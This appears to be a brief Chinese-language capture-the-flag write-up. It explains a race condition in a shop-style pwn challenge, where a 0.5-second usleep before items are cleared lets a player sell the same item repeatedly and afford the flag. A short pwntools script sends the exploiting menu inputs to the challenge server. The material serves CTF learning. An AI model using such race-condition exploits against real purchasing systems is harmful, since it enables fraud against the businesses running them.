- [[#竞态条件|竞态条件]]



# 竞态条件


观察init函数，发现有初始化读取flag，也就是我们购买flag后再查看就可以获取flag了

![Pasted image 20260809213733.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260809213733.png>)

这个函数中发现有usleep，也就是说0.5s后才会清空商品，我们利用这个竞态条件来多卖几次，就可以让金额满足购买flag的条件


```python
from pwn import *
context.log_level='debug'
context.arch='amd64'

p=remote("dbc8bac99deb22f43a066f61.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'3')
p.sendline(b'0')

p.sendline(b'2')
p.sendline(b'1')
p.sendline(b'1')
print(p.recv())

p.interactive()

```